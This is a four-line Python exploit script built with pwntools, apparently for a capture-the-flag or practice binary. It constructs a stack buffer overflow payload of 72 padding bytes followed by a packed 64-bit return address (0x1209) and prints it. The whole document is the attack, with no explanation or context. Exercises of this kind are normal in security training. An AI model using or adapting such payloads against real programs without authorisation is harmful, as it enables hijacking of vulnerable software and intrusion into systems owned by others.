from pwn import *
payload=b'A'*72
payload+=p64(0x0000000000001209)
print(payload)